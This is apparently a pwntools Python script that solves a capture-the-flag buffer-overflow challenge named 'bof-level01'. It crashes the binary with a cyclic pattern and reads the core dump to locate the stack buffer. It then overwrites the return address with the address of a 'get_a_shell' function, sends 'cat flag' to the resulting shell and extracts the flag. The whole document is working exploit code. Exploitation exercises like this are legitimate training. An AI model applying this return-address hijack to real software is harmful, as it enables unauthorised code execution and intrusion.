from pwn import *

DEBUG = False # flag to swap between development mode and final execution

elf = ELF("./bof-level01")

# crash the program!
io = elf.process(env={}, setuid=False) # setuid False is necessary to dump a core file
crashing_payload = cyclic(128)
io.sendline(crashing_payload)
io.wait() # wait for the program to terminal
core = io.corefile
buffer_address = core.stack.find(crashing_payload) # find the payload on the stack in the core dump

if DEBUG:
  context.terminal = ["tmux", "splitw", "-h"]
  context.log_level = "DEBUG"
  io = elf.debug(env={})
else:
  io = elf.process(env={})

# exploit the program!

# 48 bytes of padding, followed by "abcdefgh" (0x6867666564636261) and "ABCDEFG" (0x4847464544434241) to overwrite,
# then more bytes to overwrite the saved RBP, and finally the address of get_a_shell to overwrite

addr_get_a_shell = p32(elf.symbols['get_a_shell'])

buf = io.recvline()
io.sendline(48 * b"A" + b"abcdefgh" + b"ABCDEFGH" + 4*b"BBBB"+ addr_get_a_shell)


# get the flag
# io.interactive()

sleep(0.5)

io.sendline(b"cat flag")
import re
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
